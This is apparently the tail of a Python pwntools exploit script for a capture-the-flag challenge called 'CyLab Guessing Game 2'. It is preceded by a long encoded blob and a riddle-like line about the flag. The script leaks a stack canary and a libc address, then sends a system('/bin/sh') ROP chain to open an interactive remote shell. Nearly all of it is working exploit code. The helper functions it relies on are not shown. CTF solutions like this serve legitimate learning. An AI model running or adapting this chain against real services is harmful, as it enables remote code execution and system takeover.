UQldjMVpIU2xaWGJGSmFZVEpvUkZwSGVHRlNNWEJGVld4U1RsWXhTa2xXYWtvd1lURmtTRk5zV2xoaWEzQldWbXhhUzFOR1ZYZFhiVVpyVWxSV1dGWkhNVzlVYkZwWVQwaHNXRll6VW1oWlZFWmhaRVpPYzJKSGFGUlRSVXBYVjFkMFlXUXlWbk5YYmxKT1ZsZFNWRmxyV2t0bGJHUnlXa2hPVjAxWFVrZFZNblF3VmpBeFYyTkdhRmRoYTFwVFdsVmtTMUl4Y0VkVmJXaE9WMFZLWVZZeFpEUmhNa2w0WWtaa2FsSnRhSEpWYWtKaFZERlNWMWR0Um14aVJtdzFXbFZrTUdGRk1WWmlSRTVWWWtaYWNsWnNaRXRTTWs1SlUyeGtVMDB5YUc5V2FrSnJWVzFXZEZSclpHRlNNbmhaVldwS2IxWnNXbk5oU0dSU1lsWmFTRlpIZEd0V1YwcElaVWhDVm1KWVRYaFpha1pUVjBkV1JtUkdaR2xTTVVwYVZrWmFiMlF4VW5OWGJrNXFVbTFvWVZsVVNtOVVSbVJYVjJ0MFQySlZjRWhaVlZwM1lVVXhXVkZZY0ZkU2JGcG9Xa1JHWVdSR1NuSmhSM1JUWWtad2RsZHNaREJaVm1SWFdrWm9hMUpyTlZaVVZscHpUVEZTVjJGRlpGZE5hMVkyV1ZWa1IxZHNXa1pYYWs1WFVsWndNMVZ0ZUd0ak1YQklaRVprVGxORlNrcFdNVnBYWVRKSmVGVnVUbUZTVm5CVldWZDRZVmRHYkhOVmEyUk9UVlpaTWxWdGREQmhNVXB6WTBSR1YxSXphRkJaVm1SR1pVZE9SMk5HYUZkTk1VcDVWbXhTUzFOdFZrZFdiazVvVWpOb1ZGWXdWa3RWUm1SWVpFZEdhMDFWTlVoV01XaHpWR3hhV0ZWc2JGWmhhMG96VmpCYVYyUkhUa1pQVm1SWFlraENObFpxU1RGa01XUnpWMnhrYWxKWWFHRlVWelZPWlVaWmQxWlVWbGROYXpWSldWVlZNV0ZXV1hsaFJXUlhZbFJHTTFWcVJuTlhSa3BaWVVab1dGSXlhSGhXVjNoaFdWWlZlR0pJVG1oU2F6VnhWVzE0ZDAxR2NFWlhibVJWWWtWd2Vsa3dhRzlXYXpGMVVXeFNWMkZyUmpSV2FrWmhZMVphYzFkck5XbGlSWEExVmpGYWEwNUdVWGhUYmtwUFZtMVNiMVZ0TlVOalJsWnhVMjA1VjFac2NFaFdWM1JyWVRBeFYySkVVbGhoTW1oVVdWUkdTbVZzUm5WUmJGcG9ZVEZ3VFZaSE1UUlpWMDV6WTBWV1ZtSlhlRTlXYlhoYVRWWmFXR1ZIT1dwTmExWTFWbTAxUzFkSFNraGxSbWhhWWtkb2RsbFZXbk5XYkdSMVdrWk9WMkV6UVhkWGExWmhWREZTYzFkWWFGUmhiRXBZV1ZkMGRrMUdWalpUYTJSVVVtczFlVll5TVhkVk1rcFhVMnh3VjJKVVJUQlZla1pQVWpKT1JsWnNVbWhsYlhoNFZrWmFZV1F3TVZkV2JsSnNVbFJzYjFadGRITk9SbFY1VGxjNVYwMVZjREJXVm1oclYwWmFjMk5GZEdGV1ZuQllWakZrUjFJeVJraGlSbWhUWVROQ1lWWnRkR0ZaVm14WVZWaG9WV0V5VWxsV01HUTBZekZWZDFwR1RsaFNiRXBaV2tWb2ExWkdXbk5qUld4YVRVWndVRlpxUmxwa01WcHhWbXhrVjAweWFGRldNVnBoV1ZkTmVWUnJhR2hTYmtKUFdXMHhibVZzV2xoalJXUnJUVlZzTlZWdGRHdFdWMFkyVm1zNVdtSkhVbkZhVlZwaFpFVXhWVlZ0YUU1aVJWa3dWbGQ0YjJJeVJsZFRibEpvVW14d1lWWnJWbmRXUmxsM1YyNU9hMUl4V2tkYVJXUjNZVlpLYzFkWWNGZGlXR2hVVldwR1lWWnJNVmRhUmxKcFVqSm9XVlpHWXpGVmJWRjRZa2hLWVZKWVVsUlVWM014VW14V1dHVkdaRmROVm5CNVdUQmFjMVl5U2xsUmEwNWhWbFp3VEZacVJrOWtWbEowWVVaT2FXRXdjREpXYTFwaFZqSlJlVk5ZYUZoaWExcFZXVmQ0UzFsV1duUk5WazVVVm14YU1GcEZaRWRoVmtweVkwUkNWMVo2UVRGV01uaGhVbXMxVmxWc1drNVdia0o1Vm0xNFlWUXlUbGRXYmxKb1VsUldiMXBYZUZkTk1WcDBUVWhvVGxJd1ZqUlphMXByVmtaa1NHVkhPVlppYmtKNlZtMTRZV05zV25Ka1JsWlRZa2hDV2xkc1ZtdFNNa1p5VFZac1VtRXpRbGxaVkVaM1ZVWmFTR1ZIUm10U01Va3lWVzE0YTJGRk1WbFJha3BZVjBoQ1NGWnRNVmRXTVU1ellrZHNVMDF0YUZaV1YzaFhaREZrUjFwR2FHeFNlbXhXV1d4YVlWTkdiRlZVYlhSWVVqQndTRmt3YUV0V1ZscHpZMFJPWVZac2NETlZiWGhoVmxaS2RHRkdaR2hOTUVZMFZteGFhMlF4VlhoWFdHaFlZV3h3VTFsWGVFdFdNV3hZWkVkR2FGSnRkRFZaZWs1dlZqQXhXRlZ1YkZWaVJuQnlWbFJLUm1Wc1JuTmpSbVJwVmtWSmVsZHNWbXRUYlZaWFYyNVdWV0pIYUhCWldIQlhWMnhrV0dWSE9WWk5WbkJZVm0wMVIxVnRTbFpYYkZaYVlURndhRlJWV25kV2JIQkdXa2RvVTJKSVFqVlhWM1JUVlRGYWRGTnJhR2hUUlhCWVdWZDBkMVJHV1hoYVJXUlVVakJhU0Zrd1pEUmhSVEIzVTJ4S1YwMVhhRE5WYWtwR1pWWldjMXBHVm1saVJYQjVWbGN4ZWsxWFRrZFhia1pVWWxSc1dGbHJXbk5PUm1SeVZXeE9hRlpVUm5sWmExSlRWMjFGZUdOSVNsaFdiSEJNV1hwR2EyTXhVbk5qUjJ4VFlraENkbFl4WkhkU01WVjRWMWhvWVZOR1dsWlpXSEJ6Vmtac2NscEVUazVXYkhCSldsVmtSMVpWTVZkaVJGWldUVzVvYUZsWGVFdFhSMVpJWVVaa2FWSXhTbFZYYTJRMFdWZFNSazFXV210U2JFcFVXV3RhZDA1V1drVlNiVVpYVFZac05WVXlkSE5WYlVwVllrWm9XbFl6VWt4Wk1uaGhVMFV4VjFwSGRGTmhNMEkxVmpKMGExSXhWWGhYYTJSWVlteHdXVmxyWkZKTlJtUlhWMnM1YWsxWFVscFpWVnB2WVZaSmVGTnRhRmRpV0VKRVZtcEJNVkl4WkhOaFJUbFhZWHBXV0ZaR1pEQmtNbFpYVlc1T1dHSnJOVmxaYTJSVFUyeFdXR1JIT1ZkTlJFWklXVEJvZDFZd01VaFZiRkpXWWxSR1ZGVXdaRTlUUjBwSFZHMXNVMDB4UlhoV2JURTBZVzFSZVZacldrNVdWMUpaVmpCa1UxUXhXblJsU0dScVZteGFlVlp0TVVkWFJrcDBaVWh3V2xaWFRURldNRnBMWkVkV1IyRkdaRTVpYkVZelYxWlNSMWxYVG5OYVNFWlRZa2RvYjFSV2FFTmxWbVJYVm0xMFUySldSalZXUjNSellWWktkR0ZHYUZWV1JVcE1WVEZhWVdNeFZuSmFSbWhwVm14d1NsWnJaREJaVjBaWFUyNU9XR0pyU2xkWlYzUjNaR3h3UlZKdFJtdFNNVnBKVlcweE1GUnNXWGhUYTJ4WFlXdHZkMWxVUm5OV01WSnlZa1pLYVdGNlZsaFhWM1JoVXpGa1IxWllaRmhpV0ZKeFdXeFdZVkl4Y0VaYVJ6bFdUV3RXTmxWWGNGZFdNVWw2WVVoR1ZXSkdjR2hXYWtaclpGWlNjMkZIYUdobGJGcFlWbTB4TkZsWFVYbFNhMlJZVjBkU2FGVnNVbk5WUm14eVYyNWtiR0pIZUZkWGEyaFBWbXN4Y21OSWJGWk5ibEo2Vm1wS1MxZFdSbkprUjBaWFZtNUNURmRzVm1GaE1rMTRZMFZrYUZJeWVHOWFWM2hoVGtaYWMxcElaRlJOYTJ3MFdXdGFhMkZzU25SaFNFcFdZV3RLYUZaRVJsTldNV1IwVW0xNGFWSnRkekZYYkZaclRVZEdTRkpxV2xOaVIzaFlWbTV3VjJWc1duTmFSWFJUVFdzMVNsVXllSGRXTWtwSlVXNXNWMVpGU21oV1ZFcFBWakZhZFZSdFJsTk5ibWhhVmxkd1MySXdOVmRYYmtwaFVrVktiMVJXVlRGTlJscDBaVWQwVjJKVmNFbGFWV00xVm0xS1ZWSnVXbHBOUm5CNlZqRmtUMUl4Y0VkaFIyeFRUVlZ3V2xadGVHdE5SMFY1VWxoa1RsWnRVbkZWYlRGdldWWnNWVk50T1ZWU2JWSllWakowTUZReVNsWmpSV2hhWVRGd2FGbFdXbUZTYkZwWldrWmthR0V4Y0c5WFZFbDRWakpTUjFWdVNsaGlWVnBVVkZjeGIxVkdaRmRWYXpsU1RWVTFlbGRyYUU5V01rcFdWMjA1VlZac2NIcFVWRVpUVmpKR1JscEdXazVoTVZreFYxWldhMUl4V1hsU2JrcFBWMFp3WVZac1duZGxWbkJYVmxob1YyRjZiRmhXVjNoclZHeEtSMWRyY0ZkTlZuQllXVlJLU21WR1ZuVlViVVpUVm01Q1ZsWnFRbXRPUm1SSFlraE9WbUV5VWs5VVZscGFUV3hXZEdONlJtbFNiSEI2VlRKd1IxWXhTWHBoUm1oYVZtMVNSMXBYZUVka1ZuQkhXa1prYkdFd2EzZFdiWGhUVWpKRmVGTlliRlJoTW5oV1dXdGtiMkl4VWxkaFJVNXNWbXh3U0ZZeU1VZGhhekZGVm10b1YwMVhhSHBXUjNoaFYwWldjMkpHV21oaE1HOTZWbXBDWVZkdFZsaFZhMmhRVm0xU1QxWnNZelJsVmxwMFRWUkNUMUpzYkROVVZsWnZWbTFGZW1GR1pGcGlSMmhQV2xWYVlXTldUbkphUms1T1ZqRkpkMWRYZEdGVU1rWllVbGhrYWxKdVFsaFpiR2hUWTJ4U2NsZHNjR3hTYkZwYVdXdGFVMkZYUmpaV2JGSllWak5TYUZkV1dsSmxSbHAxVTJ4YWFFMUlRbEpXYkZwU1pEQTVVbEJVTUQwPQ== / 10 = Flag and Flag / 10 = actual flag

# ------------------------------------------------------------
# Stage 2
# ------------------------------------------------------------

def build_stage2(
    canary: int,
    system_addr: int,
    exit_addr: int,
    bin_sh_addr: int,
) -> bytes:

    # cdecl:
    # system("/bin/sh")
    # return to exit()
    # argument = "/bin/sh"

    chain = [
        system_addr,
        exit_addr,
        bin_sh_addr,
    ]

    return make_overflow(canary, chain)


# ------------------------------------------------------------
# Main
# ------------------------------------------------------------

def main() -> int:

    parser = argparse.ArgumentParser(
        description="Verbose CyLab Guessing Game 2 exploit"
    )

    parser.add_argument(
        "host",
        help="Challenge host",
    )

    parser.add_argument(
        "port",
        type=int,
        help="Challenge port",
    )

    parser.add_argument(
        "libc",
        nargs="?",
        default=str(DEFAULT_LIBC),
        help=f"Matching 32-bit libc (default: {DEFAULT_LIBC})",
    )

    parser.add_argument(
        "--binary",
        default=str(DEFAULT_BINARY),
        help=f"Challenge ELF (default: {DEFAULT_BINARY})",
    )

    parser.add_argument(
        "--guess",
        type=int,
        default=DEFAULT_GUESS,
        help=f"Winning guess (default: {DEFAULT_GUESS})",
    )

    parser.add_argument(
        "--brute-force",
        action="store_true",
        help="Try other possible answers if the specified guess is rejected",
    )

    args = parser.parse_args()

    binary_path = Path(args.binary).resolve()
    libc_path = Path(args.libc).resolve()

    if not binary_path.is_file():
        raise FileNotFoundError(
            f"Challenge ELF not found: {binary_path}"
        )

    if not libc_path.is_file():
        raise FileNotFoundError(
            f"32-bit libc not found: {libc_path}"
        )

    # --------------------------------------------------------
    # Load and validate ELF files
    # --------------------------------------------------------

    elf = ELF(str(binary_path), checksec=False)
    libc = ELF(str(libc_path), checksec=False)

    if elf.arch != "i386" or elf.bits != 32:
        raise RuntimeError(
            f"Expected i386 binary, got {elf.arch}/{elf.bits}"
        )

    if libc.arch != "i386" or libc.bits != 32:
        raise RuntimeError(
            f"Expected i386 libc, got {libc.arch}/{libc.bits}"
        )

    for symbol in ("puts", "system", "exit"):
        if symbol not in libc.symbols:
            raise RuntimeError(
                f"Missing libc symbol: {symbol}"
            )

    if "puts" not in elf.plt or "puts" not in elf.got:
        raise RuntimeError(
            "Challenge ELF is missing puts@PLT/GOT"
        )

    if "win" not in elf.symbols:
        raise RuntimeError(
            "Challenge ELF is missing win()"
        )

    # --------------------------------------------------------
    # Display configuration
    # --------------------------------------------------------

    puts_offset = int(libc.symbols["puts"])
    system_offset = int(libc.symbols["system"])
    exit_offset = int(libc.symbols["exit"])

    bin_sh_offset = next(
        libc.search(b"/bin/sh\x00")
    )

    log.info(f"Challenge ELF: {binary_path}")
    log.info(f"Libc:          {libc_path}")

    log.info(f"Winning guess: {args.guess}")

    log.info(f"puts offset:   {hex(puts_offset)}")
    log.info(f"system offset: {hex(system_offset)}")
    log.info(f"exit offset:   {hex(exit_offset)}")
    log.info(f"/bin/sh:       {hex(bin_sh_offset)}")

    log.info(
        f"puts@PLT={hex(int(elf.plt['puts']))}, "
        f"puts@GOT={hex(int(elf.got['puts']))}"
    )

    # --------------------------------------------------------
    # Connect and exploit
    # --------------------------------------------------------

    print(
        f"\nConnecting to {args.host}:{args.port} ...",
        flush=True,
    )

    io = remote(args.host, args.port)

    try:
        print("\n========== STAGE 1: WINNING GUESS ==========", flush=True)

        guess = find_winning_guess(
            io,
            args.guess,
            args.brute_force,
        )

        print("\n========== STAGE 2: CANARY ==========", flush=True)

        canary = leak_canary(io)

        print("\n========== STAGE 3: LIBC LEAK ==========", flush=True)

        puts_addr = leak_puts(
            io,
            guess,
            canary,
            elf,
        )

        # ----------------------------------------------------
        # Calculate libc addresses
        # ----------------------------------------------------

        print("\n========== STAGE 4: LIBC BASE ==========", flush=True)

        libc_base = puts_addr - puts_offset

        if libc_base < 0 or (libc_base & 0xfff) != 0:
            raise RuntimeError(
                "The leaked puts() address does not match the supplied libc.\n"
                f"puts leak:    {hex(puts_addr)}\n"
                f"puts offset:  {hex(puts_offset)}\n"
                f"libc base:    {hex(libc_base)}\n"
                "Check that the supplied libc matches the remote service."
            )

        system_addr = libc_base + system_offset
        exit_addr = libc_base + exit_offset
        bin_sh_addr = libc_base + bin_sh_offset

        log.success(f"libc base: {hex(libc_base)}")
        log.success(f"system():  {hex(system_addr)}")
        log.success(f"exit():    {hex(exit_addr)}")
        log.success(f"/bin/sh:   {hex(bin_sh_addr)}")

        # ----------------------------------------------------
        # Send second ROP chain
        # ----------------------------------------------------

        print("\n========== STAGE 5: SPAWN SHELL ==========", flush=True)

        stage2 = build_stage2(
            canary,
            system_addr,
            exit_addr,
            bin_sh_addr,
        )

        sendlineafter(
            io,
            NAME_PROMPT,
            stage2,
            "Send second ROP payload: system('/bin/sh')",
        )

        # ----------------------------------------------------
        # Shell interaction
        # ----------------------------------------------------

        print("\n========== STAGE 6: SHELL ==========", flush=True)

        print(
            "[*] Interactive shell started. "
            "Shell IO is now forwarded directly to your terminal. Run \"cat flag.txt\" to get the flag then its your wish to stay in the shell or to leave !",
            flush=True,
        )
        io.interactive()

        return 0

    finally:
        io.close()


if __name__ == "__main__":
    try:
        raise SystemExit(main())

    except Exception as exc:
        log.failure(str(exc))
        raise
